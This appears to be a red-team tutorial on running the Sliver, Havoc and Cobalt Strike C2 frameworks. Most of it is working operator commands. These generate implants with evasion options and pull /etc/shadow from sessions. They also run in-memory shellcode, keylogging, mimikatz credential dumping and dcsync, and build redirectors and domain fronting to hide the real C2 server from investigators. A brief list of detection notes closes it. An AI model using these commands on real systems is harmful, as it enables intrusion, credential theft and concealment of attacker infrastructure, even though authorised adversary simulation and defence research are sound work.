# C2 Frameworks — Cobalt Strike, Sliver & Havoc

## Overview

C2 (Command & Control) frameworks are the operational backbone of real adversary simulations. Three major open-source/post-exploitation frameworks: Cobalt Strike (commercial, gold standard), Sliver (open-source, modern), and Havoc (open-source, Cobalt Strike-like).

---

## 1. Sliver — Open-Source C2

### Install

```bash
# Install Sliver server
curl https://sliver.sh/install | sudo bash
sliver

# In sliver console:
```

### Setup listener & generate implant

```bash
# Start HTTPS listener
sliver > https --domain yourdomain.com --port 443 -L YOUR_IP

# Or HTTP listener
sliver > http --port 80 -L YOUR_IP

# Generate implant
sliver > generate --http YOUR_IP:80 --os linux --name linux-bot
# Offers to save the binary

# Generate Windows implant
sliver > generate --https YOUR_IP:443 --os windows --name win-bot --mtls

# Generate with evasion (obfuscation)
sliver > generate --https YOUR_IP:443 --os windows --name stealth --debug --skip-symbols --max-size 5000000
```

### Interact with sessions

```bash
# List active sessions
sliver > sessions

# Interact with a session
sliver > use SESSION_ID

# Run commands
sliver (linux-bot) > whoami
sliver (linux-bot) > ifconfig
sliver (linux-bot) > ps

# Upload/download files
sliver (linux-bot) > upload /path/to/tool.exe C:\Windows\Tasks\tool.exe
sliver (linux-bot) > download /etc/shadow

# Execute shellcode in memory
sliver (linux-bot) > execute-shellcode /path/to/shellcode.bin

# Pivot to internal network
sliver (linux-bot) > pivots
```

### Armory — community extensions

```bash
sliver > armory install execute-assembly
sliver > armory install rubeus
sliver > armory install seatbelt
sliver > armory install sharpup
```

---

## 2. Havoc — Modern C2 Framework

### Install

```bash
git clone https://github.com/HavocFramework/Havoc.git
cd Havoc
make
./havoc server --profile ./profiles/havoc.yaotl -v

# In another terminal
./havoc client
```

### Configure a listener

```
Teamserver → Listeners → Add
  - Name: https-listener
  - Protocol: HTTPS
  - Bind: 0.0.0.0:443
  - Host: your-ip
  - Secure: true (or false for HTTP)
```

### Generate agent

```
Attack → Payload → Windows
  - Listener: https-listener
  - Format: EXE (or DLL, Shellcode)
  - Architecture: x64
  - Sleep: 5 (seconds between beaconing)
  - Jitter: 20 (% randomness)
  - Output: Generate
```

### Agent commands

```
help                  # List all commands
screenshot            # Take a screenshot
keylog                # Keylogger
shell whoami          # Run command
download C:\file.txt
upload /local/file
memeory-inject PID    # Inject into process
pivot add SMB smb-pipe-name  # Pivot to internal network
```

---

## 3. Cobalt Strike — Commercial (Conceptual)

Cobalt Strike is the industry standard. Features:

### Malleable C2 Profiles

Configure every aspect of network traffic to blend in:

```
# profile.profile — Customizes traffic to look like a legitimate service
http-get {
    set uri "/api/v2/analytics";
    client {
        header "Accept" "application/json";
        metadata {
            base64url;
            prepend "user=";
            header "Cookie";
        }
    }
    server {
        header "Content-Type" "application/json";
        output {
            base64url;
            print;
        }
    }
}
```

### Key Cobalt Strike concepts

```bash
# Listeners: HTTP, HTTPS, DNS, SMB, TCP
# Beacons: Lightweight agent that checks in periodically
# Sessions: Interactive shell sessions
# Aggressor Scripts: Automation and customization

# Common aggressor commands:
beacon> shell whoami
beacon> execute-assembly /path/to/SharpView.exe
beacon> mimikatz sekurlsa::logonpasswords
beacon> dcsync lab.local administrator
beacon> socks 1080  # Start SOCKS proxy for pivoting
```

---

## 4. C2 Infrastructure Setup

### Domain fronting

Route traffic through a CDN to hide the real C2 server:

```bash
# 1. Register a domain (e.g., cdn-service.com)
# 2. Point it to Cloudflare
# 3. Create a CNAME to your backend through Cloudflare
# Traffic goes: Target → Cloudflare → Your C2
# Cloudflare IPs are trusted, so traffic looks legitimate
```

### Redirectors

```bash
# A cheap VPS that forwards traffic to your real C2
# On redirector:
sudo socat TCP-LISTEN:443,reuseaddr,fork TCP:C2_REAL_IP:443

# If redirector is burned, deploy a new one
# The real C2 IP is never exposed
```

### Frontable domains

```bash
# Use a legitimate service's CDN (cloudfront, azure CDN, fastly)
# Configure your C2 domain to point to their CDN
# Traffic to "cdn.service.com/c2-path" hits your C2

# Investigators see only CDN IPs
```

---

## 5. Beacon Configuration

### Beacon settings comparison

| Setting | Sliver | Havoc | Cobalt Strike |
|---|---|---|---|
| Protocol | HTTP/HTTPS/mTLS/DNS | HTTP/HTTPS/SMB | HTTP/HTTPS/DNS/SMB/TCP |
| Sleep interval | Configurable | Configurable | Configurable |
| Jitter | 0-100% | 0-100% | 0-100% |
| Max retries | Configurable | Configurable | Configurable |
| Kill date | Configurable | — | Configurable |
| Obfuscate stack | — | Yes | Yes |
| SMB named pipe | Yes | Yes | Yes |

### Evasion settings (Sliver)

```bash
# Obfuscation options at generation time
generate --http YOUR_IP \
  --os windows \
  --name stealth \
  --debug \                # Disable strip symbols
  --skip-symbols \         # Remove Go symbols
  --disable-sgn \          # Disable shikata ga nai
  --max-size 7000000 \     # Increase size
  --limit-datetime "2026-01-01" \  # Self-destruct date
  --reconnect 60           # Reconnect interval
```

---

## 6. Pivoting

### Sliver pivot

```bash
# From an existing session:
sliver (agent) > pivots add tcp-pivot --bind 0.0.0.0:1080

# On your machine, use as SOCKS proxy
proxychains4 curl http://internal-server/admin
```

### Havoc pivot

```bash
# In Havoc agent console:
pivot add SMB pipe-name
# Other agents can connect through this pipe

# For TCP pivot:
pivot add TCP 0.0.0.0:1080
```

---

## 7. Full Lab Script

```bash
#!/bin/bash
# C2 framework lab — Sliver + Havoc setup

LAB_DIR="/tmp/c2-lab"
mkdir -p $LAB_DIR
cd $LAB_DIR

echo "========================================="
echo "C2 Framework Lab"
echo "========================================="

# Install Sliver
echo ""
echo "[1] Sliver setup..."
if ! command -v sliver &>/dev/null; then
    curl https://sliver.sh/install | sudo bash
fi

# Generate a Sliver implant
echo ""
echo "[2] Generating Sliver implant..."
sliver << 'EOF' > /dev/null 2>&1
generate --http 127.0.0.1:80 --os linux --name lab-bot --save $LAB_DIR
exit
EOF

if [ -f "$LAB_DIR/lab-bot" ]; then
    echo "  [+] Implant created: $LAB_DIR/lab-bot"
    ls -la "$LAB_DIR/lab-bot"
fi

# Install Havoc
echo ""
echo "[3] Havoc setup..."
if [ ! -d "$LAB_DIR/Havoc" ]; then
    git clone --depth=1 https://github.com/HavocFramework/Havoc.git 2>/dev/null
fi

echo ""
echo "[4] Available C2 frameworks:"
echo "  Sliver  — sliver (server) + sliver-client (operator)"
echo "  Havoc   — ./havoc server + ./havoc client"
echo "  CS      — Paid license required"

echo ""
echo "To start lab:"
echo "  sliver                    # Start Sliver server"
echo "  cd Havoc && make && ./havoc server"
echo ""

echo "[+] Lab complete."
```

---

## C2 Framework Comparison

| Feature | Cobalt Strike | Sliver | Havoc |
|---|---|---|---|
| Price | $3,500/yr | Free (OSS) | Free (OSS) |
| Malleable C2 | Yes | Yes (via config) | Yes |
| EDR evasion | Advanced | Moderate | Good |
| Community | Large | Growing | Growing |
| Aggressor scripts | Yes | Armory | Lua plugins |
| Pivoting | Full | Good | Good |
| Source available | No | Yes | Yes |

---

## Defense Notes

- **Beaconing detection**: Look for periodic outbound connections with jitter (every ~60s)
- **JA3/JA3S fingerprinting**: Detect C2 TLS stacks
- **DNS beaconing**: Look for TXT queries to suspicious domains
- **Process injection**: Monitor for CreateRemoteThread, VirtualAllocEx calls
- **Domain fronting**: Detect by checking SNI vs Host header mismatch
- **C2 frameworks are tools, not magic** — operational security still matters
- After this lab: set up a Sliver server, generate an implant, and see the beacon traffic in Wireshark
